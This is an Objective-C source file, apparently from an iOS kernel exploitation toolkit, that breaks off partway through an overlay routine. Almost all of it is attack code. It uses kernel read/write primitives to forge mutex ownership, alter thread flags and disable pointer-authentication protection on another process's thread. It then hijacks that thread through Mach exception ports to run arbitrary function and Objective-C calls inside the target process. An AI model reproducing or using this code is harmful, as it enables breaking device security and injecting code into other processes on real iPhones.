#import "duo_milestone.h"

#import "demo_target.h"
#import "duo_worker_io.h"
#import "krw_private.h"

#import <dlfcn.h>
#import <dirent.h>
#import <mach-o/loader.h>
#import <fcntl.h>
#import <sys/stat.h>
#import <syslog.h>
#import <errno.h>
#include <sys/stat.h>
#include <sys/types.h>
#import <mach-o/dyld.h>
#import <mach/arm/thread_status.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/task_info.h>
#import <objc/runtime.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <unistd.h>

static NSString* const KRWDuoRCErrorDomain = @"com.0xjohnny.krw.duo-rc";

static const uint64_t kDuoUserVAMask = 0x7fffffffffULL;

enum {
    RCASTGuard = 0x1000,
    RCOSReasonGuard = 23,
    RCThreadInMachException = 0x8000,
    RCArmMachineThreadDisableUserJOP = 0x1,
    RCArmThreadState64NoPtrauth = 0x1,
    RCArmThreadState64IBSignedLR = 0x2,
    RCArmThreadState64KernelSignedPC = 0x4,
    RCArmThreadState64KernelSignedLR = 0x8,
};

typedef struct {
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t flags;
} RCDuoThreadState;

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint32_t flavor;
    uint32_t oldStateCount;
    RCDuoThreadState state;
    uint64_t padding[2];
} RCDuoExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCount;
    RCDuoThreadState state;
} RCDuoExceptionReply;

_Static_assert(sizeof(RCDuoThreadState) == 0x110, "unexpected ARM_THREAD_STATE64 layout");
_Static_assert(sizeof(RCDuoExceptionMessage) == 0x160, "unexpected exception message layout");
_Static_assert(sizeof(RCDuoExceptionReply) == 0x13c, "unexpected exception reply layout");
static _Atomic int gRCDuoHelperExited;
static _Atomic int gRCDuoHelperResult;
static RCDuoWorkerIO gRCDuoWorkerIO;
static BOOL gRCDuoWorkerIOQuarantined;

static void RCLog(krw_log_block_t logger, NSString* format, ...);
static NSError* RCError(NSInteger code, NSString* message);

// The forged mutex owner must perform the real wake. It stays in userspace
// until commanded, while the controller waits for the autonomous worker.
typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} RCDuoMutexWakeContext;

enum {
    RCDuoMutexWakeStarting = 0,
    RCDuoMutexWakeReady = 1,
    RCDuoMutexWakeRun = 2,
    RCDuoMutexWakeDone = 3,
    RCDuoMutexWakeCancel = 4,
    RCDuoMutexWakeCancelled = 5,
};

typedef struct {
    uint32_t localSharedCacheSlide;
    uint32_t targetSharedCacheSlide;
    BOOL translateSharedCache;
} RCDuoAddressSpace;

static void RCDuoHelperExitTrampoline(void* rawResult) {
    atomic_store_explicit(&gRCDuoHelperResult, (int)(uintptr_t)rawResult, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperExited, 1, memory_order_release);
    pthread_exit(rawResult);
}

static void* RCDuoMutexWakeThread(void* rawContext) {
    RCDuoMutexWakeContext* context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(), memory_order_relaxed);
    int starting = RCDuoMutexWakeStarting;
    if (!atomic_compare_exchange_strong_explicit(&context->phase, &starting, RCDuoMutexWakeReady, memory_order_release, memory_order_acquire)) {
        atomic_store_explicit(&context->result, KERN_ABORTED, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled, memory_order_release);
        return NULL;
    }
    int phase = RCDuoMutexWakeReady;
    while (phase == RCDuoMutexWakeReady) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    }
    if (phase == RCDuoMutexWakeRun) {
        kern_return_t kr = thread_set_exception_ports(context->dummyThread, 0, context->exceptionPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
        atomic_store_explicit(&context->result, kr, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeDone, memory_order_release);
    } else {
        atomic_store_explicit(&context->result, KERN_ABORTED, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled, memory_order_release);
    }
    return NULL;
}

static BOOL RCDuoIssueMutexWake(RCDuoMutexWakeContext* context, BOOL* wakeThreadReleased, NSError** error) {
    if (!context || atomic_load_explicit(&context->phase, memory_order_acquire) != RCDuoMutexWakeReady) {
        if (error && !*error) *error = RCError(54, @"dedicated mutex wake thread was not ready");
        return NO;
    }
    atomic_store_explicit(&context->phase, RCDuoMutexWakeRun, memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context->phase, memory_order_acquire) == RCDuoMutexWakeDone) break;
        usleep(10000);
    }
    int phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    int kr = atomic_load_explicit(&context->result, memory_order_relaxed);
    BOOL released = phase == RCDuoMutexWakeDone;
    if (wakeThreadReleased) *wakeThreadReleased = released;
    if (!released || kr != KERN_SUCCESS) {
        if (error && !*error) *error = RCError(54, [NSString stringWithFormat:@"dedicated dummy mutex wake failed: released=%d result=0x%x", released, kr]);
        return NO;
    }
    return YES;
}

static void RCLog(krw_log_block_t logger, NSString* format, ...) {
    va_list args;
    va_start(args, format);
    NSString* line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    fprintf(stderr, "%s\n", line.UTF8String ?: "RC DUO log encoding failed");
    if (logger) logger(line);
}

static NSError* RCError(NSInteger code, NSString* message) {
    return [NSError errorWithDomain:KRWDuoRCErrorDomain code:code userInfo:@{NSLocalizedDescriptionKey : message}];
}

static BOOL RCFail(NSError** error, NSInteger code, NSString* message) {
    if (error && !*error) *error = RCError(code, message);
    return NO;
}

BOOL krw_duo_worker_io_quarantined(void) {
    return gRCDuoWorkerIOQuarantined;
}

static BOOL RCRead(uint64_t address, void* value, size_t size, NSError** error, NSString* label) {
    if (krw_kreadbuf(address, value, size) == KRWStatusOK) return YES;
    return RCFail(error, 71, [NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@", label, address, krw_last_error()]);
}

static BOOL RCRead64(uint64_t address, uint64_t* value, NSError** error, NSString* label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCRead32(uint64_t address, uint32_t* value, NSError** error, NSString* label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCWrite64(uint64_t address, uint64_t value, NSError** error, NSString* label) {
    if (krw_kwrite64(address, value) == KRWStatusOK) return YES;
    return RCFail(error, 72, [NSString stringWithFormat:@"%@ write at 0x%016llx failed: %@", label, address, krw_last_error()]);
}

static BOOL RCQuiesceTransport(uint32_t timeoutMs, NSError** error, NSString* phase) {
    if (krw_transport_quiesce(timeoutMs) != KRWStatusOK) {
        if (error) {
            *error = RCError(74, [NSString stringWithFormat:@"transport quiesce %@ failed: %@", phase, krw_last_error()]);
        }
        return NO;
    }
    return YES;
}

static BOOL RCReadPointer(uint64_t address, uint64_t* value, NSError** error, NSString* label) {
    return RCDemoReadPointer(address, value) || RCFail(error, 20, [NSString stringWithFormat:@"%@ is not a valid kernel pointer", label]);
}

// Each selected mask indexes an exception_action entry whose first eight bytes
// hold the signed port pointer. Preserve the array's 42-bit allocation tag.
static BOOL RCExceptionActionPortsAreClear(uint64_t rawActions, exception_mask_t masks, uint32_t actionSize, BOOL* portsClear, NSError** error, NSString* label) {
    if (!portsClear) return RCFail(error, 170, @"missing exception-action state output");
    *portsClear = NO;
    if (rawActions == 0) {
        *portsClear = YES;
        return YES;
    }
    uint64_t actions = RCDemoPointerForAccess(rawActions);
    if (!RCDemoKernelPointer(actions) || actionSize < sizeof(uint64_t) || actionSize > 0x80 || (actionSize & 7u))
        return RCFail(error, 170, [NSString stringWithFormat:@"%@ has an invalid action array or entry size", label]);
    for (unsigned type = 1; type < 32; ++type) {
        if (!(masks & (UINT32_C(1) << type))) continue;
        uint64_t port = 0;
        uint64_t offset = (uint64_t)type * actionSize;
        uint64_t address = 0;
        if (__builtin_add_overflow(actions, offset, &address) || !RCRead64(address, &port, error, [NSString stringWithFormat:@"%@ action[%u] port", label, type])) {
            return RCFail(error, 170, @"exception-action address overflow");
        }
        if (port != 0) return YES;
    }
    *portsClear = YES;
    return YES;
}

static BOOL RCResolveProcByName(const char* wanted, uint64_t* procOut, pid_t* pidOut, NSError** error) {
    pid_t pid = RCDemoPIDForName(wanted);
    if (pid <= 1 || !RCDemoResolveProcByPID(pid, procOut)) return RCFail(error, 24, [NSString stringWithFormat:@"process %s was not found", wanted]);
    if (pidOut) *pidOut = pid;
    return YES;
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name, uint64_t* threadOut, NSError** error) {
    return RCDemoResolvePortKobject(selfTask, name, threadOut) || RCFail(error, 29, @"invalid thread kobject");
}

static mach_port_t RCCreateExceptionPort(NSError** error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:@"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port)) mach_port_destruct(mach_task_self(), port, 0, 0);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage* message, mach_msg_timeout_t timeout, NSError** error, NSString* label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head, options, 0, sizeof(*message), port, timeout, MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    return RCFail(error, 31, [NSString stringWithFormat:@"%@ exception wait failed: 0x%x", label, kr]);
}

static BOOL RCReplyException(RCDuoExceptionMessage* message, const RCDuoThreadState* state, NSError** error, NSString* label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg((mach_msg_header_t*)(void*)&reply, MACH_SEND_MSG, sizeof(reply), 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    return RCFail(error, 32, [NSString stringWithFormat:@"%@ exception reply failed: 0x%x", label, kr]);
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage* message, uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD || message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode || ((observed >> 61) == GUARD_TYPE_MACH_PORT && (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

static BOOL RCDyldSlideForAddress(const void* address, intptr_t* slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void*)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread, RCDuoThreadState* state, NSError** error) {
    uint64_t options = 0;
    if (!RCRead64(kernelThread + RCThreadOptionsOffset, &options, error, @"helper thread options")) return NO;
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + RCThreadOptionsOffset, marked, error, @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError* restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + RCThreadOptionsOffset, options, &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:@"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

// Clear TH_IN_MACH_EXCEPTION immediately before replying. XNU then validates
// and signs the user state on the normal exception-return path.
static BOOL RCPrepareCrossProcessExceptionReply(uint64_t kernelThread, uint64_t originalOptions, NSString* phase, NSError** error) {
    if (originalOptions & RCThreadInMachException) {
        if (error) *error = RCError(109, @"target was already handling a Mach exception before arming");
        return NO;
    }
    if (!RCWrite64(kernelThread + RCThreadOptionsOffset, originalOptions, error, [phase stringByAppendingString:@" TH_IN_MACH_EXCEPTION clear"]) ||
        !RCQuiesceTransport(180000, error, [@"state-reply-" stringByAppendingString:phase])) {
        return NO;
    }
    return YES;
}

// XNU installs and signs the action for the target thread_ro allocation.
static BOOL RCSetExceptionPortWithTRODance(uint64_t selfTask, uint64_t targetTro, mach_port_t dummyThreadMach, uint64_t dummyThread, uint64_t dummyTro, exception_mask_t masks,
                                           mach_port_t exceptionPort, const RCDuoTROPostWakePlan* postWake, BOOL* actionsMayBeInstalled, BOOL* dummyMutexSafe, krw_log_block_t logger,
                                           NSError** error) {
    const RCDemoLayout* o = RCDemoCurrentLayout();
    pthread_t helperPthread = NULL, wakePthread = NULL;
    mach_port_t helperMach = MACH_PORT_NULL, wakeMach = MACH_PORT_NULL;
    uint64_t helperThread = 0, wakeThread = 0;
    RCDuoMutexWakeContext* wakeContext = NULL;
    uint32_t ownerCtid = 0;
    BOOL helperResumed = NO, wakeThreadReleased = NO, success = NO;
    if (actionsMayBeInstalled) *actionsMayBeInstalled = NO;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    void* setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!setPorts) {
        if (error) *error = RCError(47, @"missing thread_set_exception_ports symbol");
        goto cleanup;
    }
    atomic_store_explicit(&gRCDuoHelperExited, 0, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperResult, KERN_FAILURE, memory_order_relaxed);
    int createError = pthread_create_suspended_np(&helperPthread, NULL, (void* (*)(void*))setPorts, NULL);
    if (createError != 0 || !helperPthread) {
        if (error) *error = RCError(48, [NSString stringWithFormat:@"TRO helper pthread_create_suspended_np failed: %d", createError]);
        goto cleanup;
    }
    helperMach = pthread_mach_thread_np(helperPthread);
    if (!MACH_PORT_VALID(helperMach)) {
        goto cleanup;
    }
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread, error)) goto cleanup;
    uint64_t dummyMutex = 0;
    RCDuoThreadState state = {0};
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(helperMach, ARM_THREAD_STATE64, (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(49, [NSString stringWithFormat:@"TRO helper thread_get_state failed: 0x%x", kr]);
        goto cleanup;
    }
    // These helpers authenticate and resign PC/LR for this suspended thread.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState), "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    arm_thread_state64_set_pc_fptr(signedState, setPorts);
    arm_thread_state64_set_lr_fptr(signedState, (void (*)(void*))RCDuoHelperExitTrampoline);
    memcpy(&state, &signedState, sizeof(state));
    state.x[0] = dummyThreadMach;
    state.x[1] = masks;
    state.x[2] = exceptionPort;
    state.x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.x[4] = ARM_THREAD_STATE64;
    if (!RCSetThreadState(helperMach, helperThread, &state, error)) {
        goto cleanup;
    }
    wakeContext = calloc(1, sizeof(*wakeContext));
    if (!wakeContext) {
        if (error) *error = RCError(49, @"could not allocate dedicated mutex wake context");
        goto cleanup;
    }
    wakeContext->dummyThread = dummyThreadMach;
    wakeContext->exceptionPort = exceptionPort;
    int wakeCreateError = pthread_create(&wakePthread, NULL, RCDuoMutexWakeThread, wakeContext);
    if (wakeCreateError != 0 || !wakePthread) {
        if (error) *error = RCError(49, [NSString stringWithFormat:@"dedicated mutex wake pthread_create failed: %d", wakeCreateError]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wakeContext->phase, memory_order_acquire) == RCDuoMutexWakeReady) break;
        usleep(10000);
    }
    wakeMach = atomic_load_explicit(&wakeContext->threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(wakeMach) || atomic_load_explicit(&wakeContext->phase, memory_order_acquire) != RCDuoMutexWakeReady) {
        if (error && !*error) *error = RCError(49, @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (!RCResolvePortKobject(selfTask, wakeMach, &wakeThread, error) || !RCRead32(wakeThread + o->thread_ctid, &ownerCtid, error, @"dedicated mutex-wake owner ctid") ||
        !RCRead64(dummyThread + o->thread_mutex_lck_mtx_data, &dummyMutex, error, @"initial dummy TRO mutex")) {
        if (error && !*error) *error = RCError(49, @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (ownerCtid == 0 || ownerCtid >= UINT32_C(0x40000000)) {
        if (error) *error = RCError(49, [NSString stringWithFormat:@"wake owner CTID 0x%x does not satisfy max-store ordering", ownerCtid]);
        goto cleanup;
    }
    if (dummyMutex != 0) {
        if (error) *error = RCError(49, [NSString stringWithFormat:@"dummy TRO mutex was not initially clear: 0x%016llx", dummyMutex]);
        goto cleanup;
    }
    // Do not target the dummy after changing its owner until the worker proves
    // the ownerless handoff. The dedicated owner performs the later wake.
    if (dummyMutexSafe) *dummyMutexSafe = NO;
    // The worker performs dependent kernel I/O while the controller cannot.
    RCDuoTROPlan plan = {
        .helperThread = helperThread,
        .dummyThread = dummyThread,
        .dummyTro = dummyTro,
        .targetTro = targetTro,
        .masks = masks,
        .dummyMutex = dummyThread + o->thread_mutex_lck_mtx_data,
        .ownerCtid = ownerCtid,
    };
    if (postWake) plan.postWake = *postWake;
    if (!RCDuoWorkerIOTROBegin(&gRCDuoWorkerIO, &plan, error)) goto cleanup;
    kr = thread_resume(helperMach);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(50, [NSString stringWithFormat:@"TRO helper thread_resume failed: 0x%x", kr]);
        goto cleanup;
    }
    helperResumed = YES;
    RCDuoTROResult workerResult = {0};
    BOOL scriptPassed = RCDuoWorkerIOTROFinish(&gRCDuoWorkerIO, &workerResult, error);
    BOOL ownerless = (workerResult.flags & RCDuoTROResultOwnerless) != 0;
    BOOL quiesced = (workerResult.flags & RCDuoTROResultQuiesced) != 0;
    if (!ownerless || !quiesced) goto cleanup;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    if (actionsMayBeInstalled) *actionsMayBeInstalled = (workerResult.flags & RCDuoTROResultRetargetAttempted) != 0;
    // The forged owner must also wake a helper whose stack proof failed.
    if (!RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased, error)) {
        if (dummyMutexSafe) *dummyMutexSafe = NO;
        goto cleanup;
    }
    unsigned waitTicks = 0;
    unsigned wakeRetries = 0;
    for (; waitTicks < 500; ++waitTicks) {
        if (atomic_load_explicit(&gRCDuoHelperExited, memory_order_acquire)) break;
        /* The exact ownerless store can land just before the blocked
         * helper finishes enqueuing on the mutex.  A successful first
         * zero-mask call then has no waiter to wake.  Once ownerless and
         * quiesced are proved above, repeat the same ordinary kernel
         * lock/unlock at one-second boundaries.  Never trigger the target
         * AST until the helper's real return trampoline reports success. */
        if (waitTicks != 0 && (waitTicks % 100) == 0 && wakeRetries < 3) {
            ++wakeRetries;
            kern_return_t retryKR = thread_set_exception_ports(dummyThreadMach, 0, exceptionPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
            if (retryKR != KERN_SUCCESS) break;
        }
        usleep(10000);
    }
    int helperResult = atomic_load_explicit(&gRCDuoHelperResult, memory_order_relaxed);
    BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited, memory_order_acquire);
    if (!helperExited || helperResult != KERN_SUCCESS) {
        if (error)
            *error = RCError(54, [NSString stringWithFormat:@"queued TRO helper failed to return: "
                                                            @"exited=%d result=0x%x wake_retries=%u",
                                                            helperExited, helperResult, wakeRetries]);
        goto cleanup;
    }
    if (!scriptPassed) {
        goto cleanup;
    }
    if (postWake && !RCDuoWorkerIOTROTrigger(&gRCDuoWorkerIO, error)) {
        goto cleanup;
    }
    success = YES;
cleanup:
    if (helperResumed) {
        usleep(20000);
    } else if (helperPthread && (!dummyMutexSafe || *dummyMutexSafe)) {
        pthread_cancel(helperPthread);
    }
    if (MACH_PORT_VALID(helperMach) && (!dummyMutexSafe || *dummyMutexSafe)) {
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    if (wakeContext) {
        int wakePhase = atomic_load_explicit(&wakeContext->phase, memory_order_acquire);
        BOOL wakeMayExit = !dummyMutexSafe || *dummyMutexSafe;
        if (wakeMayExit && (wakePhase == RCDuoMutexWakeStarting || wakePhase == RCDuoMutexWakeReady)) {
            atomic_store_explicit(&wakeContext->phase, RCDuoMutexWakeCancel, memory_order_release);
            for (unsigned tick = 0; tick < 200; ++tick) {
                wakePhase = atomic_load_explicit(&wakeContext->phase, memory_order_acquire);
                if (wakePhase == RCDuoMutexWakeCancelled) break;
                usleep(10000);
            }
        }
        wakePhase = atomic_load_explicit(&wakeContext->phase, memory_order_acquire);
        if (wakePthread && (wakePhase == RCDuoMutexWakeDone || wakePhase == RCDuoMutexWakeCancelled)) {
            pthread_join(wakePthread, NULL);
            wakeThreadReleased = YES;
        }
        if (wakeThreadReleased) {
            if (MACH_PORT_VALID(wakeMach)) mach_port_deallocate(mach_task_self(), wakeMach);
            free(wakeContext);
        } else if (wakePthread) {
            RCLog(logger, @"RC DUO CLEANUP wake_owner_quarantined=1 phase=%d reboot_required=1", wakePhase);
        } else {
            free(wakeContext);
        }
    }
    return success;
}

static BOOL RCDuoTranslateSharedCacheAddress(RCDuoAddressSpace* space, uint64_t localAddress, BOOL requireImageSlide, uint64_t* targetAddress, NSError** error, NSString* label) {
    uint64_t canonical = localAddress & kDuoUserVAMask;
    if (!space->translateSharedCache) {
        if (!canonical || canonical > kDuoUserVAMask) return RCFail(error, 164, [NSString stringWithFormat:@"invalid shared-cache address for %@", label]);
        *targetAddress = canonical;
        return YES;
    }
    uint32_t localSlide = space->localSharedCacheSlide;
    uint32_t targetSlide = space->targetSharedCacheSlide;
    if (!canonical || localSlide == UINT32_MAX || targetSlide == UINT32_MAX || (localSlide & 0x3fff) != 0 || (targetSlide & 0x3fff) != 0 || canonical < localSlide)
        return RCFail(error, 164, [NSString stringWithFormat:@"invalid shared-cache mapping for %@", label]);
    if (requireImageSlide) {
        intptr_t imageSlide = 0;
        if (!RCDyldSlideForAddress((const void*)(uintptr_t)canonical, &imageSlide) || imageSlide < 0 || (uint64_t)imageSlide > UINT32_MAX || (uint32_t)imageSlide != localSlide)
            return RCFail(error, 164, [NSString stringWithFormat:@"%@ was not in the expected local shared cache", label]);
    }
    uint64_t translated = canonical - localSlide + targetSlide;
    if (!translated || translated > kDuoUserVAMask) return RCFail(error, 164, [NSString stringWithFormat:@"translated shared-cache address was invalid for %@", label]);
    *targetAddress = translated;
    return YES;
}

static BOOL RCDuoRemoteDispatch(RCDuoAddressSpace* space, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort, RCDuoExceptionMessage* pending, BOOL* pendingActive,
                                uint64_t function, const uint64_t* arguments, NSUInteger argumentCount, const uint64_t* savedRegisters, NSUInteger savedRegisterCount, uint64_t* result,
                                NSError** error, NSString* label) {
    if (!*pendingActive || !function || argumentCount > 8 || savedRegisterCount > 10 || (savedRegisterCount && !savedRegisters))
        return RCFail(error, 160, [NSString stringWithFormat:@"invalid remote dispatch %@", label]);
    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(space, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    RCDuoThreadState state = pending->state;
    if (!(state.flags & RCArmThreadState64NoPtrauth)) return RCFail(error, 168, @"target exception state requires pointer authentication");
    state.flags &= ~(RCArmThreadState64IBSignedLR | RCArmThreadState64KernelSignedPC | RCArmThreadState64KernelSignedLR);
    state.pc = targetFunction;
    state.lr = UINT64_C(0x401);
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger index = 0; index < argumentCount; ++index) state.x[index] = arguments[index];
    for (NSUInteger index = 0; index < savedRegisterCount; ++index) state.x[19 + index] = savedRegisters[index];
    if (!RCPrepareCrossProcessExceptionReply(targetThread, targetOriginalOptions, label, error) || !RCReplyException(pending, &state, error, label)) {
        return NO;
    }
    *pendingActive = NO;
    RCDuoExceptionMessage next = {0};
    if (!RCWaitException(exceptionPort, &next, MACH_MSG_TIMEOUT_NONE, error, label)) return NO;
    *pending = next;
    *pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 && next.code[1] == UINT64_C(0x401);
    if (!valid) return RCFail(error, 161, [NSString stringWithFormat:@"remote call %@ did not reach the return sentinel", label]);
    if (result) *result = next.state.x[0];
    return YES;
}

static uint64_t RCDuoClass(RCDuoAddressSpace* space, const char* name) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
      dlopen("/System/Library/Frameworks/Foundation.framework/Foundation", RTLD_NOW);
      dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
      dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore", RTLD_NOW);
    });
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(space, (uint64_t)(uintptr_t)objc_getClass(name), NO, &target, NULL, [NSString stringWithFormat:@"class:%s", name]);
    return target;
}

static uint64_t RCDuoSelector(RCDuoAddressSpace* space, const char* name) {
    union {
        SEL selector;
        uintptr_t raw;
    } value = {
        .selector = sel_registerName(name),
    };
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(space, value.raw, NO, &target, NULL, [NSString stringWithFormat:@"selector:%s", name]);
    return target;
}

static BOOL RCDuoRemoteMessage(RCDuoAddressSpace* space, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort, RCDuoExceptionMessage* pending, BOOL* pendingActive,
                               uint64_t objcMsgSend, uint64_t receiver, const char* selector, NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4, uint64_t* result,
                               NSError** error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(space, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) return RCFail(error, 165, [NSString stringWithFormat:@"selector translation failed for %s", selector]);
    return RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount, NULL, 0, result, error,
                               [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoEnableNoPtrauthThreadState(uint64_t targetThread, uint64_t originalMachineFlagsWord, NSError** error) {
    uint64_t desired = originalMachineFlagsWord | (uint64_t)RCArmMachineThreadDisableUserJOP;
    if (desired != originalMachineFlagsWord && !RCWrite64(targetThread + RCThreadMachineFlagsOffset, desired, error, @"target ARM_MACHINE_THREAD_DISABLE_USER_JOP")) {
        return NO;
    }
    uint64_t readback = 0;
    if (!RCRead64(targetThread + RCThreadMachineFlagsOffset, &readback, error, @"target machine flags readback") || readback != desired) {
        if (error && !*error) *error = RCError(168, [NSString stringWithFormat:@"target no-ptrauth flag readback mismatch: got=0x%016llx expected=0x%016llx", readback, desired]);
        return NO;
    }
    return YES;
}

static BOOL RCAppendCString(char* table, size_t capacity, size_t* length, const char* string, size_t* offset) {
    if (!string) return NO;
    size_t size = strlen(string) + 1;
    if (*length > capacity || size > capacity - *length) return NO;
    *offset = *length;
    memcpy(table + *length, string, size);
    *length += size;
    return YES;
}

static BOOL RCDuoRunOverlay(RCDuoAddressSpace* space, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort, RCDuoExceptionMessage* pending, BOOL* pendingActive,
                            krw_log_block_t logger, NSError** error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t appClass = RCDuoClass(space, "UIApplication");
    uint64_t windowClass = RCDuoClass(space, "UIWindow");
    uint64_t imageClass = RCDuoClass(space, "UIImage");
    uint64_t imageViewClass = RCDuoClass(space, "UIImageView");
    uint64_t stringClass = RCDuoClass(space, "NSString");
    uint64_t numberClass = RCDuoClass(space, "NSNumber");
    uint64_t animationClass = RCDuoClass(space, "CABasicAnimation");
